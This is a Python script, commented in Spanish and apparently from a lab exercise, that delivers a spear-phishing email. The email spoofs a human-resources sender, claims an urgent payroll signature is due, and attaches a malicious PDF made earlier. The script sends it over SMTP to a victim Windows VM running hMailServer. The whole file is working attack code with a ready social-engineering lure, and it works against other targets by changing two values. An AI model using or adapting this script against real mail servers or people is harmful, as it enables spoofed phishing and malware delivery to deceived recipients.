import smtplib
from email.message import EmailMessage

# --- CONFIGURACIÓN DEL ATAQUE ---
IP_VICTIMA = "192.168.6.130"  # <--- CAMBIA ESTO por la IP de tu VM Windows
EMAIL_DESTINO = "juan.perez@blackwood.lab" 
EMAIL_SPOOF = "rrhh@empresa.lab" # Simulamos ser Recursos Humanos
ARCHIVO_MALICIOSO = "factura_xe.pdf" # El PDF generado en el paso anterior

msg = EmailMessage()
msg['Subject'] = "AVISO IMPORTANTE: Nómina pendiente de firma"
msg['From'] = EMAIL_SPOOF
msg['To'] = EMAIL_DESTINO
msg.set_content("""
Hola,

Detectamos un error en su última planilla de pago.
Por favor, revise el documento adjunto y firme digitalmente si es correcto.

Le agradecemos, el documento debe ser firmado antes de las 17:00 horas , por el cierre del sistema, el pago podría retrasarse.

Atentamente,
Departamento de RRHH
""")
	
# Adjuntar el PDF
try:
    with open(ARCHIVO_MALICIOSO, 'rb') as f:
        file_data = f.read()
        file_name = f.name
        msg.add_attachment(file_data, maintype='application', subtype='pdf', filename=file_name)
except FileNotFoundError:
    print(f"ERROR: No se encuentra el archivo {ARCHIVO_MALICIOSO}. Genéralo primero.")
    exit()

# Enviar al servidor hMailServer de la víctima
print(f"Conectando a {IP_VICTIMA} para enviar exploit...")
try:
    # Conectamos al puerto 25 de la máquina víctima
    with smtplib.SMTP(IP_VICTIMA, 25) as smtp: 
        smtp.send_message(msg)
        print(">>> ATAQUE ENVIADO CON ÉXITO <<<")
except ConnectionRefusedError:
    print("ERROR: No se pudo conectar. Verifica que:")
    print("1. hMailServer esté corriendo en la víctima.")
    print("2. El firewall de Windows en la víctima permita el puerto 25.")
except Exception as e:
    print(f"Ocurrió un error: {e}")
